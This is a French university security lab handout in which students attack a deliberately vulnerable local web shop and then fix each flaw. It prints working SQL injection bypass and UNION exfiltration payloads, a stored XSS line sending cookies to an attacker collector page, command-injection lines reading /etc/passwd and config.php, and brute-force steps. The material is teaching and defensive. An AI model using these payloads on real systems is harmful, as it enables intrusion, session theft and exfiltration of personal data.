# 🛠️ LAB 9

**Module :** Introduction à la Sécurité des Systèmes (GI2)  
**Enseignant :** Pr. Mohammed NASRI  
**Objectif :** Attaquer une boutique web volontairement vulnérable (injection SQL, XSS, injection de commande, brute force), puis la corriger (requêtes préparées, bcrypt, moindre privilège, échappement + CSP, validation d'entrée, verrouillage + captcha) et savoir expliquer, pour chaque correction, où était le problème et quelle est la solution.

> **Règle :** ces techniques ne s'utilisent que dans ce lab, ou sur des systèmes pour lesquels vous avez une autorisation écrite. Ailleurs, c'est une infraction pénale. Le lab tourne entièrement en local, dans des conteneurs Docker : rien n'est exposé sur Internet.

---

# 📥 À faire avant la séance

Ces étapes demandent **Internet** et prennent du temps : faites-les **chez vous, avant la séance**. En cours, le démarrage sera instantané et ne nécessitera plus de réseau.

### 1. Installer Docker
**Docker Desktop** (Windows, macOS) : https://www.docker.com/products/docker-desktop/ . Sous Linux : Docker Engine et le plugin `docker compose`.

### 2. Récupérer le dossier du lab
Récupérez le dossier **`lab9`** du dépôt du cours (bouton **Code › Download ZIP**, ou `git clone https://github.com/nasri-lab/introduction-cybersecurity.git`), puis ouvrez un terminal **dans `labs/lab9`**.

### 3. Télécharger et construire les images
C'est l'étape qui télécharge tout (images de base + paquets). Dans `labs/lab9` :
```powershell
docker compose pull            # télécharge l'image phpMyAdmin
docker compose build           # construit web / db / attaquant (télécharge php, mysql, python, paquets)
```
Vérifiez que les images sont en cache :
```powershell
docker images | findstr -i "lab9 phpmyadmin mysql php"   # PowerShell
docker images | grep -Ei "lab9|phpmyadmin|mysql|php"     # bash
```
→ Vous devez voir les images `lab9-web`, `lab9-db`, `lab9-attaquant`, `phpmyadmin` et `mysql`.

> Une fois cette étape faite, tout reste en cache local : la séance peut se dérouler **sans Internet**.

---

## Démarrer le lab (en séance)

Dans un terminal, placez-vous dans le dossier **`lab9`**, puis :
```powershell
docker compose up -d
docker compose ps
```
→ **`injlab-db`, `injlab-web`, `injlab-attaquant` à l'état `running`.**

La première fois, attendez ~20 s que MySQL finisse son initialisation :
```powershell
docker compose logs db | findstr "ready for connections"   # PowerShell
docker compose logs db | grep "ready for connections"      # bash
```

Le lab met en scène **trois machines** : la cible (la boutique + son SSH), la base de données, et le poste de l'attaquant. Vous y accédez par ces adresses :

| Adresse | À quoi elle sert |
|---|---|
| http://localhost:8080 | **La cible** : la boutique *ShopLab* que vous allez attaquer. Vous arrivez sur sa page de connexion. |
| http://localhost:8081/cookies.php | **Côté attaquant** : la page où atterrissent les cookies volés par l'XSS (étape 4). |
| `ssh -p 2222 <user>@localhost` | **Le service SSH de la cible** : la porte attaquée par le brute force (étape 6). |
| http://localhost:8082 | **phpMyAdmin** : pour visualiser le contenu des bases `app` et `rh` (login `root` / `rootpass`). |

L'application est **unique** : tout commence par la **connexion**, et les fonctionnalités (recherche, livre d'or, diagnostic, admin) sont **à l'intérieur**, accessibles une fois authentifié. Vous ne connaissez aucun mot de passe : votre premier travail est justement d'entrer.

---

# Exercice 1 — Hack

Vous jouez l'attaquant. Reproduisez chaque étape et **notez ce que vous obtenez** : l'exercice 2 corrigera chaque faille.

---

### 1. Contourner le formulaire de connexion (injection SQL)

Sur http://localhost:8080, vous êtes devant le formulaire de **connexion**. En interne, il exécute :
```sql
SELECT username, role FROM utilisateurs
WHERE username = '<saisie>' AND password = '<md5(saisie)>'
```

Dans le champ **Nom d'utilisateur**, saisissez (mot de passe laissé **vide**) :
```
' OR '1'='1' -- 
```
> ⚠️ Gardez l'**espace** après `--` (commentaire MySQL).

→ **Vous êtes authentifié en `admin`** et **redirigé vers l'espace membre**, avec accès à toutes les fonctionnalités, dont la **console d'administration**.

**Questions.** Pourquoi `' OR '1'='1' -- ` renvoie-t-il une ligne ? Testez `admin' -- ` : que se passe-t-il ? Notez l'erreur SQL affichée quand vous saisissez juste `'`.

---

### 2. Recherche → UNION et exfiltration d'une autre base

Ouvrez **Recherche**. La zone de saisie occupe toute la largeur, et **la requête SQL réellement exécutée s'affiche sous le formulaire** : utilisez-la pour construire vos injections pas à pas. La requête de base est :
```sql
SELECT nom, description FROM produits WHERE nom LIKE '%<saisie>%'
```

**a) Nombre de colonnes**
```
clavier' ORDER BY 2 -- 
clavier' ORDER BY 3 -- 
```
→ **`ORDER BY 3` déclenche une erreur** : il y a **2** colonnes.

**b) Exfiltrer les utilisateurs** (même base)
```
zzz' UNION SELECT username, password FROM utilisateurs -- 
```
→ **La liste des comptes et de leurs hash MD5 s'affiche.**

**c) Découvrir les autres bases**
```
zzz' UNION SELECT schema_name, '' FROM information_schema.schemata -- 
```
→ Vous voyez notamment la base **`rh`**.

**d) Découvrir les tables et leurs colonnes** (reconnaissance de la base `rh`)
```
zzz' UNION SELECT table_name, '' FROM information_schema.tables WHERE table_schema='rh' -- 
zzz' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema='rh' AND table_name='employes' -- 
```
→ Vous apprenez que `rh.employes` contient `nom`, `poste`, `cin`, `rib`, `salaire`. **Vous savez maintenant quoi voler.**

**e) Exfiltrer la base RH** (autre base, car le compte SQL est sur-privilégié)
```
zzz' UNION SELECT nom, rib FROM rh.employes -- 
zzz' UNION SELECT nom, CONCAT(cin,' | ',salaire) FROM rh.employes -- 
```
→ **Noms, RIB, CIN et salaires** sortent d'une base qui n'a rien à voir avec la boutique.

**Questions.** Notez tous les hash récupérés. Pourquoi l'appli peut-elle lire la base `rh` ?

---

### 3. Casser les mots de passe MD5

Les mots de passe sont stockés en **MD5 non salé**. Récupérez les hash de l'étape 2b et cassez-les :
- **En ligne** : collez un hash sur un service de rainbow tables (ex. crackstation.net).
- **Hors ligne** (optionnel) : `hashcat -m 0` ou `john --format=raw-md5` avec un dictionnaire.

→ **Vous retrouvez les mots de passe en clair** (ex. `admin` → `password`).

**Question.** Pourquoi le MD5 non salé tombe-t-il en quelques secondes ?

---

### 4. XSS stockée et vol de session

Ouvrez **Livre d'or** : les messages sont affichés tels quels. Publiez ce message :
```html
<script>new Image().src='http://localhost:8081/collect.php?c='+encodeURIComponent(document.cookie)</script>
```

Le script s'exécute dans le navigateur de **chaque** visiteur du livre d'or.

**Simuler la victime admin.** Dans un **autre navigateur** (ou une fenêtre privée) : connectez-vous en `admin` (étape 1), puis ouvrez le livre d'or.

**Côté attaquant.** Ouvrez http://localhost:8081/cookies.php → **vous récupérez le `PHPSESSID` de l'admin.**

**Rejeu de la session, dans le navigateur (sans mot de passe).** Dans le navigateur de l'attaquant (celui qui n'est **pas** connecté) :
1. Allez sur http://localhost:8080 (vous êtes sur la page de connexion).
2. Ouvrez les outils de développement (**F12**).
   - **Chrome** : onglet *Application* › *Cookies* › `http://localhost:8080`.
   - **Firefox** : onglet *Stockage* › *Cookies* › `http://localhost:8080`.
3. Remplacez la valeur du cookie **`PHPSESSID`** par celle qui a été volée (créez le cookie s'il n'existe pas).
4. Naviguez vers http://localhost:8080/admin.php.

→ **Vous êtes admin, sans avoir saisi de mot de passe** : la session est détournée.

**Questions.** Pourquoi ce cookie a-t-il pu être lu par le JavaScript de l'étape ? (Indice : regardez l'attribut `HttpOnly` du cookie dans les outils de développement.) Que changerait sa présence ?

---

### 5. Injection de commande

Ouvrez **Diagnostic** : l'outil exécute `ping -c 1 <cible>`. Testez d'abord un enchaînement de commande, puis la lecture de fichiers sensibles :
```
127.0.0.1 ; id
127.0.0.1 ; cat /var/www/html/config.php
127.0.0.1 ; cat /etc/passwd
```
→ `id` confirme l'exécution ; **`config.php` révèle les identifiants de connexion à la base** (`webapp` / `webapp123`) ; **`/etc/passwd` liste les utilisateurs système** (`alice`, `bob`, `carla`, `david`, `webadmin`, `backup`…).

**Conserver le `/etc/passwd` pour l'étape suivante.** Copiez la sortie de `cat /etc/passwd` depuis la page et collez-la dans un fichier nommé **`etc-passwd.txt`**, enregistré **dans le dossier `lab9`** (à côté de `docker-compose.yml`).

**Question.** Quelle partie de la saisie a permis d'enchaîner une 2ᵉ commande ?

---

### 6. Brute force SSH avec les comptes trouvés (script Python)

Le script `brute_ssh.py` lit les comptes du `/etc/passwd` récupéré et teste le dictionnaire `dictionnaire.txt` sur le SSH de la cible.

> ⚠️ Ne pas confondre : **`dictionnaire.txt`** = les mots de passe à *essayer* ; **`etc-passwd.txt`** = les *utilisateurs* de la cible.

Transférez votre `etc-passwd.txt` dans le conteneur attaquant, puis lancez :
```powershell
docker compose cp etc-passwd.txt attaquant:/tmp/etc-passwd.txt
docker compose exec attaquant python3 /scripts/brute_ssh.py /tmp/etc-passwd.txt
```
→ **Plusieurs comptes tombent** (`alice:soleil`, `bob:azerty`, …). Le compte `backup` **résiste** (mot de passe fort).

**Question.** Pourquoi réutiliser les comptes de `/etc/passwd` est-il efficace ?

---

### 7. Brute force du formulaire de connexion

Le formulaire n'a **aucune** limite de tentatives. `brute_login.py` teste le même dictionnaire sur la page de connexion :
```powershell
docker compose exec attaquant python3 /scripts/brute_login.py --user alice
```
→ **Le mot de passe d'`alice` est trouvé** en quelques essais.

**Question.** Combien de requêtes ont suffi ? Qu'est-ce qui n'a rien ralenti ?

---

# Exercice 2 — Fix (renforcement en profondeur)

Les fichiers corrigés sont dans **`web/app-fix/`**. Déposez-les dans le conteneur, puis rejouez l'attaque pour **prouver** qu'elle échoue.

> Déploiement d'un fichier corrigé :
> ```powershell
> docker compose cp web/app-fix/<fichier> web:/var/www/html/<fichier>
> ```

---

### Fix 1 & 2 — Injection SQL : requêtes préparées
```powershell
docker compose cp web/app-fix/inc.php       web:/var/www/html/inc.php
docker compose cp web/app-fix/login.php     web:/var/www/html/login.php
docker compose cp web/app-fix/recherche.php web:/var/www/html/recherche.php
```
Rejouez `' OR '1'='1' -- ` et les payloads UNION → **plus de contournement, plus d'exfiltration.** (La recherche affiche désormais la requête **préparée** : la saisie est un paramètre, pas du code.)

> **Bilan du fix : injection SQL**
> - **Problème :** la saisie était concaténée dans la requête.
> - **Cause :** mélange entre le code (SQL) et les données (saisie).
> - **Solution :** **requêtes préparées** (`mysqli_prepare` + `bind_param`) : la base reçoit la structure de la requête séparément des valeurs.

---

### Fix — Base de données : moindre privilège
```powershell
docker compose exec -T db mysql -uroot -prootpass < web/app-fix/fix-droits.sql
```
Rejouez `zzz' UNION SELECT nom, rib FROM rh.employes -- ` (sur la version non encore corrigée de la recherche) → **« access denied » sur `rh`** : même injectée, il n'y a plus rien à voler côté RH.

> **Bilan du fix : moindre privilège**
> - **Problème :** une faille sur l'appli donnait accès à **toutes** les bases.
> - **Cause :** compte MySQL sur-privilégié (droits sur `app` **et** `rh`).
> - **Solution :** droits minimaux (`SELECT/INSERT/UPDATE/DELETE` sur `app` seulement), cloisonnement des bases.

---

### Fix 3 — Mots de passe : MD5 → bcrypt
```powershell
docker compose exec -T db mysql -uroot -prootpass app < web/app-fix/fix-motdepasse.sql
```
(La version corrigée de `login.php` vérifie avec `password_verify`.) → **Même volés, les hash ne se cassent plus** au dictionnaire en temps raisonnable.

> **Bilan du fix : stockage des mots de passe**
> - **Problème :** MD5 non salé, cassable instantanément.
> - **Cause :** fonction rapide + pas de sel → rainbow tables.
> - **Solution :** **bcrypt** (salé, lent), via `password_hash` / `password_verify`.

---

### Fix 4 — XSS & vol de session
`inc.php` (déjà déployé) pose le cookie **`HttpOnly`** + `SameSite` + un en-tête **CSP** ; déployez aussi :
```powershell
docker compose cp web/app-fix/commentaires.php web:/var/www/html/commentaires.php
```
Republiez le payload `<script>…</script>` → **le script s'affiche comme du texte** ; et dans les outils de développement, le cookie `PHPSESSID` est maintenant marqué `HttpOnly` : `document.cookie` ne le voit plus, le vol échoue.

> **Bilan du fix : XSS**
> - **Problème :** message affiché tel quel + cookie lisible en JS.
> - **Cause :** pas d'échappement en sortie ; cookie sans `HttpOnly`.
> - **Solution :** **échappement de sortie** (`htmlspecialchars`), cookie `HttpOnly` + `SameSite`, et **CSP** en défense en profondeur.

---

### Fix 5 — Injection de commande
```powershell
docker compose cp web/app-fix/diag.php web:/var/www/html/diag.php
```
Rejouez `127.0.0.1 ; cat /etc/passwd` → **« Cible invalide »** : l'entrée est validée (IP/nom d'hôte) et l'argument échappé — impossible d'enchaîner une commande ni de lire `config.php`.

> **Bilan du fix : injection de commande**
> - **Problème :** la saisie partait telle quelle au shell.
> - **Cause :** concaténation dans une commande système.
> - **Solution :** **validation stricte** (liste blanche IP/hôte) + argument échappé (`escapeshellarg`). Idéalement, éviter le shell.

---

### Fix 6 & 7 — Brute force : verrouillage + captcha
La correction du login (déjà déployée) compte les échecs **par IP** : captcha après 3 essais, **verrouillage 60 s** après 5.
```powershell
docker compose exec attaquant python3 /scripts/brute_login.py --user alice
```
→ **Le script est bloqué** avant de trouver le mot de passe.

> **Bilan du fix : brute force**
> - **Problème :** essais illimités, aussi vite que le réseau le permet.
> - **Cause :** aucune limite côté serveur.
> - **Solution :** **limitation de tentatives** (verrouillage temporaire) + **captcha**, comptés sur une clé que l'attaquant ne peut pas réinitialiser (IP), et `password_verify` (lent) qui ralentit chaque essai.
> - *Pour SSH :* auth par clés (pas de mot de passe), `fail2ban`, pas de mots de passe faibles.

---

## À rendre

1. Pour chaque attaque de l'exercice 1 : le payload et une **capture d'écran** du résultat (login admin, colonnes/données RH, cookie volé et rejeu, `config.php`, `/etc/passwd`, comptes SSH cassés).
2. Les hash MD5 récupérés et les mots de passe retrouvés.
3. La preuve, pour chaque fix, que l'attaque **échoue** après correction.
4. Pour chaque correction, **en vos propres mots** : où était le problème, pourquoi, et quelle est la solution.

**Nettoyage :**
```powershell
docker compose down -v
```

---

## Annexe — fichiers du lab

```
lab9/
├── docker-compose.yml
├── db/
│   ├── Dockerfile
│   └── init.sql
├── web/
│   ├── Dockerfile
│   ├── entrypoint.sh
│   ├── app/            (version vulnérable — exercice 1)
│   │   ├── config.php  inc.php  index.php  login.php  logout.php
│   │   ├── accueil.php  admin.php  recherche.php  commentaires.php
│   │   ├── diag.php  style.css
│   └── app-fix/        (version corrigée — exercice 2)
│       ├── inc.php  login.php  recherche.php  commentaires.php  diag.php
│       ├── fix-droits.sql  fix-motdepasse.sql
└── attaquant/
    ├── Dockerfile  collect.php  cookies.php
    ├── brute_ssh.py  brute_login.py  dictionnaire.txt
```
